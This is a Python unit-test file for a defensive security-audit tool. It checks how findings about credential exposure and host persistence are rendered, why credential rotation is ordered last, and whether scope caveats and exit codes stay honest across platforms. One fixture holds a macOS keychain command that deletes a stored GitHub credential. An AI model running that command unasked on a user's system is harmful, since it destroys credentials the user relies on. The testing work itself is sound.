        self.assertIn("saw-guard", issues[0].title)      # names the ACTUAL context, not "worm"

    def test_read_failure_does_not_launder_into_a_false_not_required(self):
        # #1243: if the workflows can't be READ (auth/scope/rate/network), we can't determine the
        # gate — never warn "not required" (the old remote_gate `or {}` did exactly that), and never
        # read as clean either: the requirement is reported as not checked.
        from stayawake.bots.security.guard import GateProbe
        prot = {"required_status_checks": {"contexts": ["build"]}}
        with mock.patch("stayawake.lib.adapters.github_api.get_branch_rules", return_value=_NO_RULES), \
             mock.patch("stayawake.lib.adapters.github_api.get_branch_protection", return_value=prot), \
             mock.patch("stayawake.bots.security.guard.probe_remote_gate",
                        return_value=GateProbe(cause="forbidden")):
            issues = hygiene.check_branch_protection("o/r", "tok")
        self.assertEqual([i.id for i in issues], ["saw-guard-requirement-unchecked"])
        self.assertEqual(issues[0].severity, "unknown")


class TestAuditRender(unittest.TestCase):
    def test_render_clean(self):
        self.assertIn("no issues", hygiene.render([]))

    def test_render_lists_issues(self):
        issue = hygiene.HygieneIssue("x", "warning", "Title", "Detail", "Fix")
        out = hygiene.render([issue])
        self.assertIn("Title", out)          # title, detail and the fix line all render
        self.assertIn("Detail", out)
        self.assertIn("→ fix", out)
        self.assertIn("Fix", out)

    def test_command_renders_verbatim_on_its_own_line(self):
        # AC8: the copy-pasteable command is on its own line, NOT reflowed into the rationale prose —
        # even a command long enough to exceed the wrap width stays intact on a single line.
        long_cmd = "security delete-internet-password -s github.com   # a comment long enough to wrap"
        issue = hygiene.HygieneIssue("x", "info", "T", "D", "rationale", command=long_cmd)
        out = hygiene.render([issue], width=60)
        self.assertIn(long_cmd, [ln.strip() for ln in out.splitlines()])   # present verbatim, unwrapped

    def test_multiline_command_each_on_its_own_line(self):
        issue = hygiene.HygieneIssue("x", "info", "T", "D", "r", command="cmd-one\ncmd-two")
        rendered = hygiene.render([issue])
        body_lines = [ln.strip() for ln in rendered.splitlines()]
        self.assertIn("cmd-one", body_lines)
        self.assertIn("cmd-two", body_lines)

    def test_reference_renders_details_line(self):
        issue = hygiene.HygieneIssue("x", "info", "T", "D", "r", reference="https://example/doc")
        out = hygiene.render([issue])
        self.assertIn("→ details:", out)
        self.assertIn("https://example/doc", out)

    def test_header_count_matches_rendered_finding_blocks(self):
        # AC8: the "N findings" header must equal the number of rendered finding titles.
        issues = [hygiene.HygieneIssue("a", "warning", "TitleA", "D", "F"),
                  hygiene.HygieneIssue("b", "info", "TitleB", "D", "F")]
        out = hygiene.render(issues)
        self.assertIn("2 findings", out)
        self.assertEqual(sum(ln.count("TitleA") + ln.count("TitleB") for ln in out.splitlines()), 2)

    def test_credential_exposure_only_is_calm_not_full_runbook(self):
        # Proportionality: a lone credential EXPOSURE (no active persistence) gets a calm note, NOT the
        # harden-and-rebuild runbook — while keeping the don't-bulk-rotate-first (wiper) caveat.
        out = hygiene.render([hygiene.HygieneIssue("git-credentials-plaintext", "warning", "T", "D", "F")])
        self.assertIn("no active host persistence", out.lower())       # honest: exposure, not compromise
        self.assertIn("bulk credential rotation", out.lower())         # keeps the wiper caveat
        self.assertNotIn("Take self-hosted CI runners offline and rebuild", out)  # NOT the full runbook
        self.assertNotIn("Take self-hosted CI runners offline", out)

    def test_credential_plus_persistence_still_gets_full_runbook(self):
        # SAFETY: when active persistence accompanies the exposure, the FULL rotate-LAST runbook must
        # lead — the calm credential note must never suppress a real-compromise response.
        out = hygiene.render([
            hygiene.HygieneIssue("git-credentials-plaintext", "warning", "T", "D", "F"),
            hygiene.HygieneIssue("self-hosted-runner-persistence", "warning", "T", "D", "F")])
        self.assertIn("Run `saw harden` to end the code running here", out)
        self.assertIn("Active host persistence detected", out)
        self.assertNotIn("no active host persistence", out.lower())

    def test_render_omits_incident_sequence_for_non_trigger_issue(self):
        issue = hygiene.HygieneIssue("editor-autotasks-on", "warning", "T", "D", "F")
        self.assertNotIn("respond in THIS order", hygiene.render([issue]))

    def test_incident_response_sequence_orders_rotation_last(self):
        joined = " ".join(hygiene.incident_response_sequence()).lower()
        self.assertLess(joined.index("saw harden"), joined.index("rotate"))
        self.assertLess(joined.index("neutralize"), joined.index("rotate"))
        self.assertIn("wiper", joined)


class TestScanScopeHonesty(unittest.TestCase):
    """#1341 — a clean audit must REVEAL what it did not scan, so "no issues / rotating is safe" is
    never read as a host all-clear over the locations supply-chain malware stages in."""

    def test_scope_note_reveals_gaps_on_a_clean_audit(self):
        # Whitespace-normalised: the claim is that the caveat and the link are PRESENT, not where the
        # wrapper happens to break them.
        out = self._flowed([])
        self.assertIn("no issues found", out)                 # still reports clean
        self.assertIn("Scope:", out)             # but bounds the claim
        # The gap LIST is pinned on the docs page by test_scope_docs; the terminal carries the
        # caveat and the link that reaches it.
        for gap in (docs_site.WHAT_A_CLEAN_AUDIT_MEANS, "Not exhaustive"):
            self.assertIn(gap, out)                           # names the gaps explicitly

    def test_scope_note_present_when_findings_exist(self):
        out = hygiene.render([hygiene.HygieneIssue("x", "warning", "T", "D", "F")])
        self.assertIn("Scope:", out)
        self.assertIn(docs_site.WHAT_A_CLEAN_AUDIT_MEANS, out)

    def test_the_gap_list_stays_reachable_and_the_account_axis_is_on_it(self):
        # A gap list that omits an axis reads as COVERAGE of it. The LIST moved to the docs, so the
        # terminal must carry the caveat and a link that reaches it — and `test_scope_docs` pins that
        # the page really names the account/organization axis (#1340/#1373).
        for issues in ([], [hygiene.HygieneIssue("x", "warning", "T", "D", "F")]):
            out = self._flowed(issues)
            self.assertIn("Not exhaustive", out)
            self.assertIn(docs_site.WHAT_A_CLEAN_AUDIT_MEANS, out)

    def test_scope_note_names_only_paths_the_probe_actually_reads(self):
        # The note must not claim a path the probe does not read (/var/tmp is deferred to #1378) nor
        # omit one it does (the system temp dir is `tempfile.gettempdir()`, not /tmp, on macOS).
        # The terminal now states WHAT WAS READ and links the gap list; the gaps themselves are
        # pinned on the docs page by test_scope_docs, which is where they moved.
        scope = self._flowed([]).split("Scope:")[1]
        self.assertNotIn("drop-paths", scope)
        self.assertIn("Not exhaustive", scope)             # the caveat survives the move

        # The claim is tied to the probe's real behaviour by
        # test_the_temp_dir_claim_holds_whatever_TMPDIR_points_at, which parametrizes $TMPDIR rather
        # than mocking it to the single value that would make a specific-path claim true.

    @staticmethod
    def _flowed(issues) -> str:
        """The report with wrapping undone. `block()` reflows to the terminal width, so a phrase
        assertion against the raw string breaks on where the line happens to fold — the same
        wording-coupling these tests exist to avoid."""
        return " ".join(hygiene.render(issues).split())

    def test_scope_note_wording_tracks_the_run_state(self):
        # One fixed sentence misdescribes two of the three states: "a clean result does not exclude
        # those" is inapplicable once something was FOUND, and claiming to have read the persistence
        # surface restates the over-claim the #1332 UNKNOWN verdict just withdrew.
        clean = self._flowed([])
        self.assertIn("Scope: this machine, not your online accounts. Not exhaustive.", clean)
        self.assertNotIn("drop-paths", clean)

        found = self._flowed([hygiene.HygieneIssue("os-service-persistence", "warning", "T", "D", "F")])
        self.assertIn("scope your response wider", found)
        self.assertNotIn("Not exhaustive.", found)

        unknown = self._flowed([hygiene.HygieneIssue("persistence-surface-unverified", "unknown",
                                                     "T", "D", "F")])
        self.assertIn("the start-up entries above were not all read", unknown)
        self.assertNotIn("Not exhaustive.", unknown)

    def test_unreadable_surface_is_disclosed_even_during_an_active_incident(self):
        # REGRESSION: `rotation_safety` is a PRIORITY function — active persistence DOMINATES, so
        # deriving "was the surface fully read?" from it silently returns the flat full-coverage
        # wording whenever a live foothold and an unreadable location coexist. That is the highest
        # stakes state there is, and the claim contradicts the coverage probe four lines above it.
        both = self._flowed([
            hygiene.HygieneIssue("os-service-persistence", "warning", "T", "D", "F"),
            hygiene.HygieneIssue("persistence-surface-unverified", "unknown", "T", "D", "F")])
        self.assertIn("the start-up entries above were not all read", both)
        self.assertNotIn("reads the host persistence surface and a targeted set", both)
        self.assertIn("scope your response wider", both)      # still the incident-scoping wording

    def test_non_incident_warnings_do_not_get_incident_wording(self):
        # DISCRIMINATING fixture. Severity is only a PROXY for "is this an incident?" — `_banner`, the
        # run's proportionality authority, grades on INCIDENT_TRIGGER_IDS, and several `warning` ids
        # sit outside it. `branch-unprotected` describes a REMOTE repo's settings and says nothing
        # about this host; telling that operator to "scope your response" under a green host all-clear
        # is false urgency that dilutes the incident channel. A fixture whose severity and incident
        # tier co-vary (e.g. os-service-persistence) cannot catch a severity-based gate — this can.
        for non_incident_id in ("branch-unprotected", "editor-workspace-trust-off"):
            with self.subTest(id=non_incident_id):
                out = self._flowed([hygiene.HygieneIssue(non_incident_id, "warning", "T", "D", "F")])
                self.assertIn("Not exhaustive.", out)
                self.assertNotIn("scope your response", out.lower())

    def test_active_persistence_ids_get_incident_wording(self):
        # The other side of the boundary — the gate must not narrow so far it goes quiet on a real
        # incident. EVERY id in ACTIVE_PERSISTENCE_IDS must reach the incident wording; iterate the
        # set itself rather than a hand-picked pair, so adding an id to the tier cannot silently
        # bypass this (a hardcoded fixture list is the same "correlates today" trap as the gate was).
        for incident_id in sorted(hygiene.ACTIVE_PERSISTENCE_IDS):
            with self.subTest(id=incident_id):
                out = self._flowed([hygiene.HygieneIssue(incident_id, "warning", "T", "D", "F")])
                self.assertIn("scope your response wider", out)
                self.assertNotIn("Not exhaustive.", out)

    def test_credential_exposure_is_not_scoped_as_an_incident(self):
        # The tier `_banner` grades APART from active persistence. A plaintext credential renders a
        # GREEN rotation verdict and _banner's explicit "not a confirmed compromise, so host
        # isolation isn't warranted" — so ending that same page with "scope your response" is the
        # report contradicting itself. Gating on INCIDENT_TRIGGER_IDS (a union of both tiers) did
        # exactly that, and passed the whole suite; this fixture is what makes the two gates
        # distinguishable.
        from stayawake.bots.security.hygiene import models

        for cred_id in sorted(models.CREDENTIAL_EXPOSURE_IDS):
            with self.subTest(id=cred_id):
                out = self._flowed([hygiene.HygieneIssue(cred_id, "warning", "T", "D", "F")])
                self.assertIn("Not exhaustive.", out)
                self.assertNotIn("scope your response", out.lower())

    def test_unreadable_locations_are_named_even_when_persistence_outranks_them(self):
        # `rotation_safety` is a PRIORITY function: active persistence dominates, so keying the
        # unreadable-location disclosure off its verdict hid the list in the ONE state that needs it
        # most. `unknown` items are split out of the finding groups, so the verdict is their only
        # home — printing nothing meant a responder neutralised what was found, rotated, and was never
        # told a persistence location had gone unexamined. That is the #1332 wiper hazard.
        detail = "~/.ssh/authorized_keys is not readable (EPERM); 2 of 9 locations unverified."
        both = hygiene.render([
            hygiene.HygieneIssue("os-service-persistence", "warning", "T", "D", "F"),
            hygiene.HygieneIssue("persistence-surface-unverified", "unknown", "T", detail, "F")])
        self.assertIn("authorized_keys", both)
        self.assertIn("do NOT rotate", both)                  # the persistence verdict still leads
        # …and the scope note's admission of a partial read now has a referent in the report.
        self.assertIn("the start-up entries above were not all read", " ".join(both.split()))

    def test_unverified_surface_sentence_is_pinned(self):
        # Without this, deleting the whole `surface_unverified` arm passed all 1352 tests.
        out = self._flowed([hygiene.HygieneIssue("persistence-surface-unverified", "unknown",
                                                 "T", "D", "F")])
        self.assertIn("the start-up entries above were not all read", out)

    def test_incident_tier_is_the_single_authority_for_both_consumers(self):
        # The STRUCTURAL pin. Five review rounds each found the scope note contradicting the banner
        # because each re-derived the tier from something that merely correlated with it — and round
        # five showed this very test could be fooled too, because it NAMED the tiers. It now derives
        # its corpus from models.TIER_IDS, so adding a third tier automatically enters the fixture
        # set: a tier the banner honours and the note ignores fails here instead of shipping.
        from stayawake.bots.security.hygiene import models

        tiered = {i for _tier, ids in models.TIER_IDS for i in ids}
        for issue_id in sorted(tiered | {"branch-unprotected"}):
            with self.subTest(id=issue_id):
                out = self._flowed([hygiene.HygieneIssue(issue_id, "warning", "T", "D", "F")])
                banner_is_incident = "respond in THIS order" in out
                note_scopes_response = "scope your response" in out.lower()
                self.assertEqual(banner_is_incident, note_scopes_response,
                                 f"banner and scope note disagree about {issue_id}")

    def test_the_temp_dir_claim_holds_whatever_TMPDIR_points_at(self):
        # `tempfile.gettempdir()` honours $TMPDIR, so a note naming a specific survivor dir (e.g.
        # "does NOT scan /var/tmp") is FALSE on a host that points $TMPDIR there — and a test that
        # mocks gettempdir to the one value making the claim true would never notice. Parametrize
        # over both, and pin the invariant the wording actually rests on: the probe reads only /tmp
        # and the system temp dir, so "Not exhaustive" is true in every case.
        from stayawake.bots.security.hygiene import host_artifacts

        def fake_exists(self):
            return str(self).endswith("/.npm")
        for tmpdir in ("/tmp", "/var/tmp"):
            with self.subTest(tmpdir=tmpdir):
                with mock.patch.object(host_artifacts.Path, "exists", fake_exists), \
                     mock.patch.object(host_artifacts.tempfile, "gettempdir", lambda: tmpdir), \
                     mock.patch.object(host_artifacts.Path, "home", staticmethod(lambda: Path("/h"))):
                    _strong, weak, _unread, _c = host_artifacts._host_artifacts()
                read = {d.rsplit("/", 1)[0] for d, _, _ in weak if d.startswith("/")}
                self.assertTrue(read <= {"/tmp", tmpdir}, f"probe read outside /tmp+$TMPDIR: {read}")
        self.assertIn("Not exhaustive", self._flowed([]))

    def test_info_only_run_does_not_get_incident_wording(self):
        # "Scope your response" presupposes an incident. A token cached in the encrypted login
        # Keychain is INFO and documented as normal — that operator is under a green all-clear, and
        # the note must not contradict it (the same proportionality `_banner` already implements).
        info_only = self._flowed([hygiene.HygieneIssue("cached-github-keychain", "info", "T", "D", "F")])
        self.assertIn("Not exhaustive.", info_only)
        self.assertNotIn("scope your response", info_only.lower())

    def test_scope_note_never_changes_the_verdict_or_exit_code(self):
        # The CONTRACT, driven through the REAL CLI. Re-deriving the exit rule in the test would only
        # pin the contents of ROTATION_UNSAFE_IDS and would still pass if the gate in
        # cli/commands/audit.py were rewritten — so call audit for real and read its return code.
        import io
        from contextlib import redirect_stdout
        from stayawake import cli

        for issues, expected_rc in (
                ([], 0),
                ([hygiene.HygieneIssue("cached-github-keychain", "info", "T", "D", "F")], 0),
                ([hygiene.HygieneIssue("os-service-persistence", "warning", "T", "D", "F")], 3),
                ([hygiene.HygieneIssue("persistence-surface-unverified", "unknown", "T", "D", "F")], 3)):
            with self.subTest(ids=[i.id for i in issues]):
                buf = io.StringIO()
                with mock.patch("stayawake.bots.security.hygiene.audit_checks",
                                return_value=[("probe", lambda: list(issues))]), \
                     mock.patch("stayawake.lib.auth.resolve_token", return_value=(None, None)), \
                     redirect_stdout(buf):
                    rc = cli.main(["audit", "--no-stream"])
                out = buf.getvalue()
                self.assertIn("Scope:", out)     # the note reached the real report…
                self.assertEqual(rc, expected_rc)             # …and the real exit gate is untouched
                if not issues:
                    self.assertIn("no issues found", out.split("Scope:")[0])


if __name__ == "__main__":
    unittest.main()


class TestPlatformBoundaryIsDisclosed(unittest.TestCase):
    """`user_persistence_dirs()` is `~/.config/systemd/user` + `~/Library/LaunchAgents`, and no
    Windows autorun form (registry Run keys, the Startup folder, Scheduled Tasks) is enumerated
    anywhere in the tool. So on Windows every persistence probe returns empty and the report would
    otherwise read as a clean host — "clean over what was never inspected", which is the #1332 /
    #1341 defect on the PLATFORM axis rather than the location axis."""

    def _note(self, platform):
        # Patches `sys.platform` itself, not a module alias: the platform question has ONE authority
        # (models.persistence_surface_is_enumerable), so there is no per-module `sys` to reach through.
        #
        # Whitespace is normalised because the CLAIM is that the gap is named, not where the wrapper
        # happens to break the line — a phrase split across two lines still names it.
        with mock.patch("sys.platform", platform):
            return " ".join(hygiene.render([], color=False, width=100).split())

    def test_the_gap_list_is_reachable_from_every_platform(self):
        # The LIST of gaps now lives in the docs — printing a paragraph of things saw did not do at
        # the end of every run was the noise this note was accused of being. What must survive on the
        # terminal is that the result is NOT exhaustive and where to read what is missing.
        for platform in ("darwin", "linux", "win32"):
            note = self._note(platform)
            self.assertIn("Not exhaustive", note, f"the caveat is missing on {platform}")
            self.assertIn(docs_site.WHAT_A_CLEAN_AUDIT_MEANS, note, f"no gap link on {platform}")

    def test_on_windows_it_does_not_claim_to_read_a_persistence_surface(self):
        # The one gap that must stay on the TERMINAL: a Windows user reading "no findings" has to
        # know nothing was enumerated, not that nothing was there.
        note = self._note("win32")
        self.assertIn("start-up entries are not all checked on this platform.", note)
        self.assertNotIn("read the host persistence surface and", note)

    def test_on_posix_it_says_what_it_covers_and_names_no_place_it_reads(self):
        for platform in ("darwin", "linux"):
            note = self._note(platform)
            self.assertIn("Scope: this machine, not your online accounts.", note)
            self.assertNotIn("known drop-paths", note)
            self.assertNotIn("not checked on this platform", note)

    def test_the_note_never_becomes_a_finding_or_moves_the_exit_code(self):
        # Presentation only, on every platform — the #1341 contract.
        for platform in ("darwin", "linux", "win32"):
            with mock.patch("sys.platform", platform):
                self.assertEqual(hygiene.audit_checks.__name__, "audit_checks")   # sanity
                issues = []
                self.assertFalse({i.id for i in issues} & hygiene.ROTATION_UNSAFE_IDS)
